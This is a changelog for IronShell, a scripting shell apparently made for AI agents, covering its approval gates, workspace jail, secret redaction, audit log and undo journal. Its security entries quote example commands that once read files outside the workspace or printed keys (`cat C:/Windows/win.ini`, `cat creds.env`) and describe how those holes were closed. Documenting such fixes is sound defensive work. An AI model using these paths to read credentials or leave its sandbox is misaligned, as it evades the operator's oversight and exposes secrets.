- Suggestions: `date` and `raise` suggest `now_iso` and `error` for a bare name too; a missing module member suggests that module's members before unrelated builtins; `ontology_describe("to-csv")` finds `to_csv`.
- Clearer errors: no internal `__` name in a projection error; `ish -c '...' x y` warns that the arguments are ignored and an empty `args()` under `-c` says to use a script; `file.replace` on a directory names `file_replace`; a path containing a tab or newline (from a backslash escape) gets a hint to use forward slashes; an import cycle names the import that closes it; a missing module names the directory paths are relative to; `sql("select 1")` says how to give it rows.
- A regex refusal quotes at most 60 characters of the pattern and states the 1 MiB size cap; it no longer repeats a huge pattern in full.
- An unclosed `[` or `{` is reported at the line it was opened on, and E_PARSE JSON carries `line` and `column`. An error inside a lambda names where the lambda was defined.
- Hints: a block of several statements where one expression is expected; an unknown name inside `${...}` suggests `\${` for a literal; `time.now()` and `str.slice`-style members that are top-level builtins say how to call them; did-you-mean covers date, regex, padding and TOML spellings; `file_insert` at line 0 and `slice(null, 1)` say what is wrong; `ish agent schema --help` names `--module`.
- An approval token from a refused `delete_lines` call approves the same call when retried with `IRONSHELL_APPROVE`; the refusal and the check judged different builtin names and paths.
- `int("99999999999999999999")` says the number does not fit in a 64-bit Int, instead of calling it not a whole number.
- A block with two statements is one parse error carrying the one-expression hint, not five.
- Suggestions: library spellings (`json.loads`, `toml.parse`, `re.findall`, `regex.match`, `filter`) suggest the IronShell builtin they mean; the unknown-name hint shows `x = ...`.
- Messages: missing-file and outside-workspace errors drop the `\\?\` prefix and name the builtin; a carriage return in a path gets the forward-slash hint; two hints lost a run of spaces; the division-by-zero hint is reworded; `date_diff` states what its default unit counts.
- `ish -b`: an assignment from a command substitution keeps its leading blanks and newlines (`x=$(printf '   a')` is `   a`); only trailing newlines are removed.
- An approval token from a refused `mv` approves the same call when retried.
- On Windows, `ish -b` names Git for Windows' `usr\bin` when a command is not found or no GNU-compatible program is installed.
- Redaction no longer breaks what it scrubs: `"password":"x"` keeps its opening quote, so a redacted JSON line still parses. An approval handle (`apv_...`) is left, so the approval `ish -b` prints for a gated command can be used, and the name of a secret variable (`DEPLOY_TOKEN: DEPLOY_TOKEN must be set`) is no longer taken for a secret.
- A missing record field's E_UNKNOWN_FIELD hint lists the record's keys when no name is close.
- `undo` reverts a file an approved `apply` wrote or deleted (one step per file), and `journal()` lists it.
- An `rm` approval says `reversible: true` when the undo journal will keep the file.
- `1.5 < 0` and the other Int/Float orderings compare as numbers instead of failing.
- `split("")` splits into characters (`"abc"` gives `["a", "b", "c"]`, `""` gives `[]`) instead of adding an empty string at each end.
- `tar_create` gzips a `.tar.gz` or `.tgz` archive; it wrote a plain tar, which `tar_list` then refused.
- `undo` of a move puts the source back as well as an overwritten destination, as one step; a move onto an existing file says `overwrites: true` in its approval.
- `undo` after a directory removal says it is not journaled, instead of "was absent before and is absent now".
- `mkdir` declares its path parameter in the ontology, and `fs_walk` documents that it lists directories too. `ish agent schema --module` of an unknown module points at `ontology_manifest()`, not an HTTP route.
- `cat` over several files keeps a file without a trailing newline apart from the next, so `cat("src/*.js") | lines | len` counts every line.
- Redacting a JSON text ends a secret value at a JSON escape, so `"API_KEY=x\nDB_PASSWORD=y"` keeps the second line (redacted) instead of dropping it.
- `audit_stats` and `audit_query` read the chained audit log `audit_verify` reads; `audit_query` takes `builtin`, with `action` as an alias.
- `group_by` keeps Int `1` and String `"1"` in different groups.
- `tar_create` names a missing member (E_NOT_FOUND) instead of a garbled tar error. Its docs say the workspace jail applies in agent mode or when a workspace is set.
- `help("")` is refused as an empty name; `format_number`'s decimals error names the range and the value; `delete_lines` errors name `delete_lines` and list its selector forms.
- `ish -b`: `read` returns 1 for a last line without a newline (assigning it), so `while read` skips it as bash does. A here-string (`<<<`) is refused as a here-string, with a pipe hint.
- A leading UTF-8 byte-order mark (Windows PowerShell writes one) is dropped by `cat`, `file.read`, `read_text`, `open` (every format) and `json.parse`; `open` of a `.json` file with a BOM failed.
- The Agent API's interactive banner goes to stderr, so stdout carries only JSON lines. `code_executed` is capped; object arguments accept `subject` or `input`; JSON `null` is IronShell null.
- A refusal from a path check names the builtin instead of starting with an empty name.
- A failed write names the path and says it cannot write, not a bare OS error.
- MCP `ironshell` and `ontology_describe` refuse an unknown argument key instead of ignoring it; a missing tool name is a JSON-RPC error object.
- A missing parameter after a subject given as the first argument names the parameter (`pow: missing required argument 'exponent'`), not "0 of 1 required". `sqrt` of a negative number says the value must be at least 0.
- A number added to or compared with an empty String says the String is empty, the usual sign of a blank CSV field. `date_diff`'s docs say it answers b minus a.
- A pipeline request without `steps`, and several requests on one `execute` stdin, get hints showing the right shape.
- `x = x + e` on a mutable String or Array, and a lambda body `acc + e` (as in `reduce`), append in place instead of copying, so building a string step by step is linear.
- `apply`'s copy step, and `dd_copy` under the jail on every platform, write through a destination handle whose link count was checked, closing the last check-then-write windows.
- `ontology_describe` of a builtin carries the same `json_schema` the `describe` action returns. `file_append`'s docs say content is appended exactly as given, with no newline added.
- `sql` and `sql_value` declare `query` as one optional String again (it rendered as `query...: String` and took extra Strings). A trailing Array still binds: the last argument may skip one optional parameter whose type it does not match.
- In agent mode, `help(...)`, `ontology_describe(...)` and `handle(id)` print the value whole instead of minting another handle.
- `tee` of a non-String value writes plain text, not the terminal's coloured rendering; a variable listing's preview is plain too.
- Agent-mode errors carry no ANSI escape codes. Undo ids are never reused within a session, an undone step keeps its id, and an unknown id says "step".
- `ish -b`: `sed s///` reads an escaped delimiter as a literal; an unterminated quote or a stray parenthesis is E_PARSE (exit 2); a refused construct inside a word names its own column.
- Appending to an array in a loop (`a = a + [x]`) is linear, not quadratic.
- Assignments in the wrong place (`a[0] = v`, two expressions on a line) and a non-Bool `where` predicate name the fix.
- `csv_columns("name.csv")` for a file that does not exist is E_NOT_FOUND, not CSV text with one column.
- `sql` names a missing source and a non-Array params argument; its params doc lists SQLite's placeholder forms and that a String binds as text.
- `delete`, `remove`, `unlink` and similar spellings suggest `rm`; `path.*` suggests the path builtins, not `math`.
- `ish -b`: a construct outside the subset inside `$(...)` or backquotes (such as `$((1+1))`) is refused before anything runs, at its own line and column; it used to run with an empty result and exit 0. A function definition is placed at column 1, an array assignment is named as one, and an arithmetic expansion inside `${x:-...}` at its own `$((`. A sed command outside the subset is named as that, not as a missing tool.
- `json_set` edits are journaled, so `undo()` reverses them; an index into a missing array is refused instead of creating an object.
- `audit_verify` of a missing log is E_NOT_FOUND naming the path, with a nonzero exit.
- Clearer errors: grep's options and invalid patterns, sql's params and a JSON file holding a Record, `to_csv`'s input, `tee`'s options, `csv_columns` of a directory; `redo` suggests `session_redo` and `get` suggests `http_get`; the MCP `ironshell` tool's description matches its schema.
- `ish -b` on Windows: a sed command outside the subset with no sed on PATH is refused with exit 2, naming the command, instead of asking for approval to run a program that is not installed.
- The read jail at the dispatcher judges a glob by its literal directory, skips a URL or `host:path` only for the builtins that take a remote location (rsync, scp, wget, `git_remote`, `http_get`), lets `audit_verify` check the configured audit log wherever it is, and leaves a NUL-bearing name to the builtin's own E_BAD_ARG.
- `file_insert` keeps a CRLF file's line endings: the inserted lines take the file's line break and every other byte is left as it was; it used to rewrite the whole file with LF.
- A directory given to a file builtin is E_BAD_ARG `is a directory, not a file`, not an operating-system denial.
- `file_patch` given a unified diff, and `file_edit` given a line past the end, say what they take (`[{find, replace}]` records; the file's line count) instead of `takes String`.
- An agent call missing its subject says that `subject` (or `input`) is the value the builtin works on and lists the valid keys.
- `to_yaml` writes an empty Record or Array as `{}` or `[]`, not Rust debug text; keeps a whole Float as `1.0`; and quotes yes, no, on, off, y and n so YAML 1.1 readers keep them as text. `from_yaml` reads `.inf` and `.nan` as Floats, decodes double-quoted escapes (`é`, `\U0001F600`, `\n`), and drops a comment after a quoted scalar.
- A JSON lines error gives the file's line and the column, in `open` and in `sql`; a CSV error under CRLF gives the right line and says how many fields the row has.
- A `from_json` parse error is not retryable; `from_toml` names a 64-bit overflow as one and gives a reason for a value missing after `=`.
- `ish -b` `sort` breaks ties between equal keys on the whole line unless `-s` (or `-u`) is given, and `-r` reverses that too, as GNU sort does; `sort -k1,1` of `b 2`, `a 1`, `b 1`, `a 2` gave `b 2` before `b 1`.
- `ish -b` `printf` reads an integer argument as a C constant, as bash does: `010` is 8, `0x1f` is 31, `'A` is 65; an invalid one (`08`, `12abc`) prints what it read, names it on stderr, and the status is 1.
- `ish -b` `sed` keeps a missing final newline on stdout, and does not join a file without one to the next file's first line, as GNU sed does.
- An error inside a `${...}` interpolation fails the string with that error, so `try` catches it; it was printed into the text as `${r.zz} [error: ...]` and the script exited 0. An unclosed `${` is E_PARSE at the `$`; it was read as if closed.
- `match` compares numeric patterns as `==` does (`1` matches `1.0`), accepts Float and negative literal patterns, takes a record literal as its subject, and says `match: no arm matches <value>` with a hint to add `_ => ...`.
- `while`, `loop` and `def` get the same no-loop-statements / functions-are-values hints `for` gets; a pipe left unparenthesized in a call argument is told that `|` binds loosest; a bare `x = x + 1` on an immutable name says `assign:` (not `let:`); `r.a.b = 1` with no `r.a` says to create it first.
- Did-you-mean needs a closer match for short names, and a swap of two neighbouring letters counts as one edit: `lenn` still offers `len` and `file.raed` offers `file.read`, while `nope` is no longer offered `Some`.
- A string literal decodes `\UHHHHHHHH` (eight hex digits) as that code point; it was kept as ten literal characters. A backslash not followed by an escape (as in `C:\Users`) is still kept.
- `format_number` rounds the exact binary value: `format_number(2.675, 2)` is `2.67` (2.675 is stored as 2.67499...); an exact tie still rounds away from zero.
- `math.pow` refuses an infinite or NaN result with E_BAD_VALUE; `10 ** 400` returned inf. `float("inf")` says IronShell numbers are finite; `int("1_000")` says it is not a decimal integer.
- `crypto.hash` names both arguments when neither is an algorithm; it named the data as the bad algorithm. `json.parse` names a lone UTF-16 surrogate escape instead of serde's `unexpected end of hex escape`. `str.substring` and `str.substr` point to `slice`.
- `ish -c` quotes strings inside an Array or Record result, as `print` does; `[a, , b]` hid the empty string in `["a", "", "b"]`.
- `file_insert` at line 1 of a UTF-8 BOM file keeps the BOM first; it was pushed into the text after the inserted line. `file_edit` keeps a leading BOM and all-CRLF line breaks (it rewrote both), and its refusals name the edit and the key.
- `to_csv` refuses a repeated column name and a NaN or infinite Float cell (with its path), as `to_json` does. `open` on a directory says it is a directory, not that it does not exist.
- `to_yaml` double-quotes and escapes control characters, DEL, U+0085, U+2028 and U+2029, which it wrote raw; `from_yaml` decodes `\f` and `\v`, and reads `0o17` and `0x1F` as Int (YAML 1.2 core), with `to_yaml` quoting strings that look like them.
- `file_write` names the element of a mixed Array that is not a String; its doc says lines are joined with `\n` and no line break follows the last.
- Tests find `ish` by `CARGO_BIN_EXE_ish`; newer Cargo builds test binaries outside `target/debug/deps`, so the old guess named a missing file. The declared-example loops take a shared lock, so `session_undo`'s examples undo only their own steps.
- `mkdir` and `rmdir` record undo steps: undo removes the directories `mkdir` created (innermost first, only while empty) and recreates a directory `rmdir` removed when it was empty; a removed tree is reported, and undo never reaches past it to an earlier step. Journal paths are normalized, so `sub/../m2` is `m2`.
- `mkdir("")`, moving a directory into itself, `rmdir` of a non-empty directory and `mkdir` over a file are refused by name instead of with an OS error. `fs_realpath` through a missing component is Null.
- `explain`, `--explain` and `explain_effects` no longer report pure for `call("rm", ...)`, a `${...}` hole that calls a builtin, an import whose module writes at top level, or a builtin passed as a value.
- A syntax error inside an imported module is E_PARSE naming the module's file, line and column, and exits 2. Importing a name the module defines without `pub` says to mark it `pub`. `import "m.ish" as a` binds `a` immutably.
- Int and Float compare exactly: `9007199254740993 == 9007199254740992.0` was true.
- `sort_by` refuses a Null, Bool or mixed-kind key and a row missing the field, which it left in input order; its order must be `asc` or `desc`. `avg` of an empty Array is E_BAD_ARG, not NaN. `first` and `last` refuse a negative count.
- `sql` refuses two result columns of one name (it kept the last), names ATTACH only for an ATTACH, and refuses parameters that are not an Array.
- `to_csv` writes a row whose only field is empty as `""`, so reading it back keeps the row. `to_yaml` quotes strings YAML 1.1 readers take as numbers or dates (`1_000`, `2026-01-02`, `+12`, `.5`).
- `\U` followed by four to seven hex digits is E_PARSE; `C:\Users` is still kept. A stray backslash outside a string hints at an earlier `\"` that ended the string.
- `printf %d` of an integer past 64 bits clamps and prints `Result too large`, as bash does. `sed --in-place[=SUFFIX]` is `-i[SUFFIX]`.
- stdlib: `factorial`, `fib`, `drop` and `repeat` refuse negative input; `union`, `intersect` and `difference` dedupe with `==`; `words` splits on any whitespace; `is_upper`/`is_lower` need a cased letter; the path helpers work on the last component; `to_json_pretty` is pretty.
- `zip_extract` and `unzip` wrote nothing and returned true for every valid zip. Every zip-slip refusal still runs before anything is written, and an archive of links only is refused instead of reported as extracted.
- `zip_create` of a lone empty folder returned true and wrote no archive; a missing member is E_NOT_FOUND and a duplicate name E_BAD_ARG instead of PowerShell's text; a corrupt zip is E_BAD_ARG `not a zip archive`. The E_TOOL_FAILED hint blames a service only for daemon clients (docker, kubectl, systemctl, ...) and names a crash status as a crash.
- `pow` of two Ints refuses an overflow with E_BAD_VALUE, as `*` does; `pow(2, 100)` returned 9223372036854775807.
- `pick` refuses a subject that is not a Record or an Array of Records; `pick("a", "b")` returned `"a"`.
- `crypto.hex_decode` refuses bytes that are not UTF-8 text, as `base64_decode` does; it replaced them with U+FFFD. `crypto.hash("sha256")` alone is refused instead of hashing the text `sha256`.
- Agent API: `/eval` without a string `code` is a 400 naming the field (it returned success with Null); `/call` of an unknown builtin is 404 E_UNKNOWN_BUILTIN with a did-you-mean, and a body of `{"args": {...}}` is unwrapped; `/builtins/file.read` and `/call/file.read` resolve module-qualified names; `sql` and `sql_value` accept a lone query by name.
- `lines`' examples no longer depend on the working directory.
- `group_by(rows, key)` works as a direct call; it said it needed pipeline input and named Group-Object. Its doc states that Name is the key's text and groups sort as text.
- `ish -b` reports a `(` after a command word (`echo (`, `echo a(b`) as a syntax error, exit 2, as bash does; it called it a function definition and exited 77.
- `x in list` inside a call is one error saying `in` is not an operator, with `contains` and `in(list)` as the alternatives; it produced dozens of cascading parse errors.
- Did-you-mean no longer offers an unrelated one-letter name (`a` suggested `b`).
- `from_yaml` names the unsupported construct (anchor, tag, block scalar, flow collection, ...) and suggests JSON; its hint was the generic `from_yaml takes String`. sql's `no such table` hint says to pass a Record of tables for a join.
- `ish agent schema --help` and the unknown-format error list the same formats.
- Float arithmetic that overflows (`1e308 * 10`) is refused with E_BAD_VALUE; it gave `inf`, though IronShell numbers are finite. `abs` of the smallest Int is refused like unary minus; it wrapped.
- The smallest Int `% -1` is 0; it was called an overflow. `pow(0, -1)` and `0 ^ -1` say division by zero, not Float overflow. `format_number(1e300, 0)` names the 1e38 cap instead of suggesting fewer decimals.
- `undo` reported `complete: true` while leaving changes: `zip_extract` and `tar_extract` journaled the archive they read instead of the files they wrote; `gzip_compress`, `file_backup`, `db_sqlite_backup`, `ssh_keygen` and the gpg/age/openssl key and crypt builtins journaled their input instead of their output; `zip_create` and `tar_create` were not journaled. Each now records the files and directories it writes.
- `ish -b` with the journal on in human mode records redirections, `tee`, `sed -i` and its backup as agent mode does, and `mkdir -p` records the directories it creates.
- `ish -b` reads `/dev/null` as an empty file on Windows, in `<` and as an operand; it said no such file.
- A missing `file_move` source says `no file or directory at x` with a path hint.
- `floor`, `ceil` and `round` raise `has no Int value` for a result outside the Int range, as `int` does; `floor(1e20)` gave 9223372036854775807.
- Undo reverses the `tee` builtin, `db_kv_set`, `db_sqlite_to_csv` and `dd_copy` (which journaled its source, not its destination); undo removes a database file a call created instead of leaving an empty one; and undoing a `chmod` that left a file read-only no longer fails with "Access is denied". Each of these reported `complete: true` while leaving the change.
- `open` of YAML with an integer too wide for an Int says `open: y.yaml: line N: integer overflow at ...` with one hint; the message and hint repeated a whole JSON error.
- An unknown module member no longer suggests an unrelated short global (`math.variance` suggested `nc`).
- In `ish -b`, `tr` with a missing operand says `tr: missing operand` and exits 1 as GNU does; `wc` pads its columns to width 7 when an operand is not a regular file (`/dev/null`, stdin); and `cut`, `mkdir`, `touch` and `grep` usage errors end with GNU's `Try '... --help'` line.
- `ish agent schema` states `if cond { a } else { b }` (it showed `if cond then a else b`, which does not parse) and lists the `%`, `^` and `!` operators; a test parses every syntax example in it.
- The did-you-mean suggester no longer offers `Some`/`None` for a lowercase name (`ontology_describe("nope")` suggested `None`).
- `ish -c '-7.5 % 2'` runs; the leading `-` was read as a flag. A script file that does not exist is E_NOT_FOUND with exit status 66, as JSON under `--agent`; it exited 1 with plain text.
- `variance` and `stddev` use a corrected two-pass sum and match Python's statistics module on large, close values.
- `date_format` names the first specifier it cannot read (`"%L" is not a specifier chrono reads`).
- zsh input refuses `setopt nullglob` followed by a glob on the same line, as documented; it printed the glob literally. `ls` of an unmatched glob under `ish -b` or `--zsh` says `No such file or directory` on Windows, not the raw "volume label syntax" error.
- `db_sqlite_to_csv` ends every row with one CRLF on Windows; rows ended `\r\r\n`. `db_sqlite_vacuum` works; it always failed with "cannot run ATTACH in safe mode".
- `sql` and `sql_value` read `.tsv` files; `sql_value("o.tsv", ...)` said "file is not a database". `sql("")` says the query is empty, a doubled `sql: sql:` prefix is gone, and unknown-column errors from `db_sqlite_insert`/`update` drop the sqlite3 CLI's "Parse error in 3rd command line argument" wrapper.



## [14.0.1] - 2026-11-08

### Changed

- Windows: `svc_create` with `restart: "always"` sets three restarts one second apart, with the non-crash flag on, so a non-zero exit restarts the service too. It was `E_UNIMPLEMENTED` before. The service control manager never restarts a service that stops cleanly, so on Windows "always" means restart on any failure. If the failure actions cannot be set, the new service is deleted.
- `from_json`, `from-json`, `sha256`, `md5`, `crypto_sign` and `crypto_verify_signature` are classed ReadLocal, not Pure: `from_json` checks whether its input names a file, and the others read `IRONSHELL_FIPS`.
- A number written straight into a letter (`12abc`, `1key`, `1_000`) is a parse error ("malformed number"). It was split into a number and a name. The `1k`/`1M`/`1G` suffixes are unchanged.
- **Breaking:** a name that nothing binds is `E_UNKNOWN_NAME` (exit 127) with a suggestion drawn from bound variables and builtins. It evaluated to null, so a misspelt variable ran on and failed far from its cause. Inside `${...}` it is the same error, not a placeholder in the text.
- **Breaking:** a number and a String do not combine in arithmetic: `"a" + 1` is E_BAD_ARG "operator Add: cannot combine String and Int"; use interpolation (`"a${1}"`) or `str()`. String repetition (`"=" * 50`) is unchanged.
- **Breaking:** Int arithmetic that overflows 64 bits (`+`, `-`, `*`, `%`, `^`, unary minus) is E_BAD_VALUE "integer overflow in operator Add"; it wrapped.
- **Breaking:** `sort` refuses a list holding Records, Bools, Arrays or nulls (E_BAD_ARG, with a hint to use `sort_by(fn(r) => r.field)`); numbers and strings sort as before.
- **Breaking:** `file_replace`, `file_patch` and `file_insert` return E_NOT_FOUND ("file_replace: pattern not found in note.txt") and write nothing when the pattern or anchor is missing. They returned `success: false` with exit 0.
- `exit(code)` runs in agent mode without approval: it ends only the ish process. It is still audited and still refused inside a transaction.

### Added

- `error(message[, extra])` raises a catchable `E_USER` error with the script's own message; fields of `extra` appear on the caught error (`catch e { e.code }` is `"E_USER"`).
- `ish script.ish a b` passes `a` and `b` to the script, read with `args()` (an Array of String; empty under `-c`). `ish -b script.sh a b` sets `$1`..`$9`, `${10}` and `$#`; `$@` and `$*` are still refused.
- `int(x)` and `float(x)` convert numbers, Bools and text: `int(" 42 ")` is 42, `int(2.9)` is 2, `int("1.5")` is E_BAD_VALUE with a hint to use `float`. `to_int`, `parse_int`, `number`, `to_float` and similar names suggest them, and the number-and-String arithmetic hint names them.
- `now_iso()` returns the current UTC time as ISO 8601 to the second (`2026-11-08T14:03:05Z`); `now_iso("local")` gives local time with its offset.

### Fixed

- A lambda handed to `map`, `where` or `reduce` sees the variables it captured: a curried `fn(n) => fn(x) => x * n` saw `n` as null there, though it worked when called directly.
- Exponent literals: `1e10`, `1.5e3` and `2.5E-3` are Float literals. In 14.0.0, `x = 1e10` gave `1` silently, `1.5e3` was E_PARSE and `2.5E-3` called an unknown builtin `E`.
- `undo` after creating a file removes it, including a bare filename (`a1.txt`) and the destinations of `file_append`, `save_json` and `file_copy`. In 14.0.0 no step was recorded, so `undo` reverted an older, unrelated step.
- A `file_patch` or `file_replace` that matches nothing no longer rewrites the file or leaves a journal step, so `undo` no longer reports a restore that did not happen.
- AGENTS.md and README: the shell-transpiler examples run as written; the PowerShell transpiler's gaps and `uniq`'s adjacent-only behaviour are stated.
- Agent errors: E_UNKNOWN_BUILTIN is retryable only when `did_you_mean` offers a real name; E_OUTSIDE_WORKSPACE is not retryable, and its hint names the workspace root instead of telling the agent to set `IRONSHELL_WORKSPACE` (widening is the operator's decision); a zero divisor is E_BAD_ARG, not retryable, with a hint about the value rather than the argument count.
- Calling a name that no builtin serves (`exec("x")`) is E_UNKNOWN_BUILTIN, not E_NEEDS_APPROVAL. Served builtins are gated as before.
- `did_you_mean` offers the module spelling first: `file_read` suggests `file.read`, not `file_rename`.
- `uniq` is described as removing adjacent duplicates only, as Unix `uniq` does, and points to `unique`/`arr.unique`. Its behaviour is unchanged.
- Arity errors count the piped subject: `math.sqrt(1,2,3)` says "at most 1", not "at most 0".
- A parse error at end of input names the last line with content: a one-line script no longer reports line 2.
- A missing path's hint names the directory relative paths resolve against, instead of telling the agent to list identifiers.
- With `--workspace`, a POSIX `cd` out of the workspace is refused, so `pwd` and where relative writes land agree. (Pinned mode without `--workspace` still allows the `cd` and refuses the write.)
- An unrecognised backslash escape in a double-quoted string keeps the backslash: `"C:\Users\adamm"` reads back intact instead of as `C:Usersadamm`. The recognised escapes (`\n`, `\r`, `\t`, `\\`, `\"`, `\$`) are unchanged, so `"C:\temp"` still contains a tab: write `\\` or single quotes for Windows paths.
- `grep` accepts a glob path and searches every match, as `cat` does; each match passes the workspace check. A directory is E_BAD_ARG ("is a directory"), not E_OS_DENIED.
- `undo`, `session_undo` and `session_redo` return E_BAD_STATE when the journal is not recording (outside agent mode, unless `IRONSHELL_JOURNAL=on`), instead of reporting a successful undo of nothing. Recording is still off by default for humans.
- `expr[i]` indexes arrays, strings and records (a negative index counts from the end; out of range is E_BAD_ARG with the length). `a[0]` no longer parses as a call, and `[5,6][1]` no longer returns `[1]`. Only a `[` written directly after a name, `)` or `]` is an index: `f [1,2]` still passes an array.
- A builtin name that nothing binds is a function value, so `g = rm` binds a callable instead of Null; calling it through the variable still passes the approval gate.
- A file move needs one approval token, and the hinted single re-run completes it.
- In agent mode, deleting a path that does not exist returns E_NOT_FOUND without asking for an approval token.
- A refused call notes when IRONSHELL_APPROVE is set but none of its tokens match; tokens are bound to the exact action and target.
- `ish --explain` on a file that does not parse prints the same E_PARSE JSON as a run and exits 2.
- Rebinding a module name or an immutable variable gives a hint about that name, not a builtin to call first.
- `sort` refuses an array that mixes numbers and strings (or other kinds) with E_BAD_ARG, and orders ints against floats by value.
- Secret redaction no longer hides the type names in signatures, such as `token: String`; the first `approve` example passes a token.
- A minus written directly after an operand is subtraction: `5-1` is 4 (it was `5` then `-1`), and `x-1`, `(5-1)`, `a[i-1]` and `len(a)-1` work. A minus after a space or an operator is still a negative number, so `f -1`, `x = -1` and `2*-3` are unchanged.
- A string or record literal directly followed by `[` indexes: `"hello"[0]` is `h` and `{k: 1}["k"]` is 1, where both silently returned the bracket as an array.
- `sort([2, 1.5, 3])` sorts its argument, as the piped form does, instead of refusing a direct call.
- `a[start:end]` fails with a hint naming the `slice` builtin, since there is no slice syntax.
- `//` directly after a value and followed only by an arithmetic expression (`7 // 2`, `a // b`) is E_PARSE with a hint to write `math.floor(a / b)`, where it silently dropped the rest of the line as a comment. `//` followed by prose (`x = 5 // note words`) is still a comment; a single word after it (`x = 5 // note`) now reads as division and is refused.
- An unclosed single- or double-quoted string is E_PARSE at the opening quote, instead of printing its text.
- `first(n)` and `last(n)` with an explicit count return an array (`first(1)` is `[10]`), so they can feed `map`; without a count they still return the element.
- `file_patch` applies a batch all-or-nothing: if any patch does not apply, nothing is written or journaled, and the result names the failed patch.
- `crypto.hash("sha256", data)` takes the algorithm first, as AGENTS.md shows; the existing forms are unchanged.
- An unknown module name (`zzzz.parse(...)`) is E_UNKNOWN_BUILTIN naming the module, with suggestions, not a record type error.
- A module call such as `"abc" | str.upper()` or `| crypto.hash("sha256")` works as a pipeline stage.
- `ontology_describe` accepts the dotted spelling of a module function (`file.replace`) and describes the builtin it runs.
- Parse errors for `=` in a comparison and for `**` name the fix (`==`, `math.pow`); `contains` on an array and `in` without a piped value name the membership form `value | in(array)`.
- Recursive `search_*` builtins skip the `.ironshell` state directory, so a search no longer matches the audit log.
- POSIX subset: `sort` runs `-k N[,M]`, `-t C`, `-s` and per-key `n`/`r` in-process and matches GNU sort, where on Windows it fell back to `sort.exe` and printed "Input file specified two times."
- POSIX subset on Windows: an unsupported flag runs a GNU-compatible program on PATH, never the Windows folder's `sort.exe` or `find.exe`; with none it exits 2 naming the flag, instead of "command not found" (127). Elsewhere it still runs the PATH program of that name. `cat -n`, printf `%x`/`%o`/`%.Nf`/`%.Ns` and sed `s/a/b/N` now run in-process.
- `ish -b` refuses a script outside the POSIX subset (a function, `case`, `$((...))`, a here-document) before running any of it, with E_POLICY_DENY naming the construct, line and column, instead of saying `sh()` is disabled.
- POSIX `grep -r PATTERN FILE` with a single file operand no longer prefixes lines with the file name, as GNU grep does; `sort` exits 2 for an unreadable input with GNU's "cannot read:" message.
- `session_end` holds the journal lock while it removes the journal directory, and on Windows retries a transient Access denied for up to half a second before reporting E_IO.
- Security: with a workspace set, the POSIX subset (`ish -b`) no longer reads or lists outside it. `cat`, `head`, `tail`, `wc`, `grep` (including `-r`), `sort`, `uniq`, `cut`, `sed`, `ls`, `find`, `<` redirection, `test -e/-f/-d/-s` and glob expansion refuse with E_OUTSIDE_WORKSPACE, as the builtins do; before, `cat ../x` and `cat C:/Windows/win.ini` printed the file.
- Security: `glob`, `stat`, `wc`, `file.exists`, the archive readers and other read builtins apply the workspace check, and it runs before any existence check, so E_NOT_FOUND no longer reveals whether a path outside the workspace exists.
- Security: secret-shaped text is redacted from error messages (message, hint, expected, got) and from the POSIX subset's output, as it already was from builtin output; a file named after a key, or `ish -b -c 'cat creds.env'`, no longer prints the key.
- `ish --explain -b` explains the script as the POSIX subset runs it, so an external program that agent mode gates is predicted as `approve` instead of `allow`.
- A read refused by the workspace check is written to the audit log as a `deny` entry, as a refused write is.
- `json.stringify`, `to-json`, `save_json` and `to-csv` write a JSON `null` (an empty CSV cell) where they wrote the text `"<null>"`; `save_json` had been putting `"<null>"` on disk.
- `ls`, `find` and `fs_realpath` report ordinary drive paths (`C:\Users\...`) instead of Windows verbatim paths (`\\?\C:\Users\...`).
- `stat`'s ontology entry declares `Record | Null`, matching its Null result for a missing path.
- Refusals whose hint is a sentence show it as written: 148 call sites (among them `zip_create` on an existing archive) read "call `remove it first; ...` first".
- A hyphenated pipeline stage such as `from-csv` or `to-csv` is an E_PARSE whose hint names the underscore builtin (`from_csv`).
- `tar_extract` creates a missing destination directory, as `zip_extract` does, after the workspace check.
- `sql`'s hint for a file it cannot read names `.jsonl`, which it reads, alongside `.json` and `.csv`.
- A `let` type annotation is checked when the value is bound: `let x: Int = "s"` is E_BAD_ARG naming the variable and both types, where it bound the string and `x + 1` gave `"s1"`. Int, Float, String, Bool, Array, Record and Null are checked; an Int is refused where Float is declared (write `1.0`).
- A caught error exposes `code`, `message`, `hint`, `retryable` and `builtin` at the top level (`catch e { e.code }`), with `e.error` still working, and `is_error(e)` is true for it; a division by zero names `operator Div` as its builtin.
- A name a module defines without `pub` is reported as "defined in mathlib.ish but not exported; mark it `pub`", instead of `unknown builtin`.
- Double-quoted strings accept `\xHH` and `\u{H..H}` escapes.
- String literals and nested interpolation work inside `${ ... }`: `"x ${"b"} c"` is `x b c`.
- A lambda called with the wrong number of arguments says "f takes 2 arguments (a, b), got 1", with a hint about lambdas rather than builtins.
- Lambda parameter defaults (`fn(a, b = 10)`) and type annotations (`fn(x: Int)`) get parse hints saying they are not supported, instead of the `==` hint.
- `while`, `for` and `loop` are E_PARSE with a hint to iterate with `map`, `where` or `reduce` over a list or `arr.range(n)`, or to recurse; a braced block with statements says a block holds one expression, instead of "expected ':' after key".

## [14.0.0] - 2026-11-06

Released as 14.0.0; no 13.0.0 was published.

### Changed

- **AetherShell is now IronShell.** This is a clean break: the old names are no
  longer read. The crate is `iron-shell` (library `iron_shell`), the LSP crate
  `iron-shell-lsp` and the Python package `ironshell`. The binary is `ish`, and
  `ae` is still installed as an alias of it. Scripts are `.ish` (agentic syntax
  `.ishg`), environment variables are `IRONSHELL_*` (`AE_TOKEN_BUDGET` and
  `AE_DETERMINISTIC` are now `IRONSHELL_TOKEN_BUDGET` and
  `IRONSHELL_DETERMINISTIC`), and the workspace state directory is `.ironshell/`.
  The user config, data and cache directories, and the OS keyring entries that
  hold API keys, are now named `ironshell`. To migrate, rename `.ae` files and
  `AETHER_*` variables, move a workspace's `.ae/` to `.ironshell/`, and store keys
  again with `ish keys store`. Service units and apt source files created by the
  shell are now prefixed `ironshell-` instead of `ae-`. Existing ones are not
  renamed, and the shell no longer recognises them as its own; the same holds
  for cron entries it disabled, now marked `# ironshell-disabled:`. Native
  plugins must export `ironshell_plugin_init` and `ironshell_plugin_deinit`, the
  MCP server reports itself as `ironshell-mcp`, and generated LLM tool names are
  prefixed `ironshell_`. Data formats are unchanged: ciphertext from
  `crypto_encrypt` and the key ids in signed audit logs keep their original
  labels, so both still verify.

- **Delete old undo journals.** Agent mode's undo journal holds the previous
  contents of files it overwrote, in plain text. Version 12.0.2 kept it in
  `aethershell/journal` under the user cache directory (`~/.cache` on Linux)
  with default permissions, and nothing removes it after the rename. Delete that
  directory. Development builds of this release may have left the same under
  `ironshell/journal` from before these directories became private.

### Added

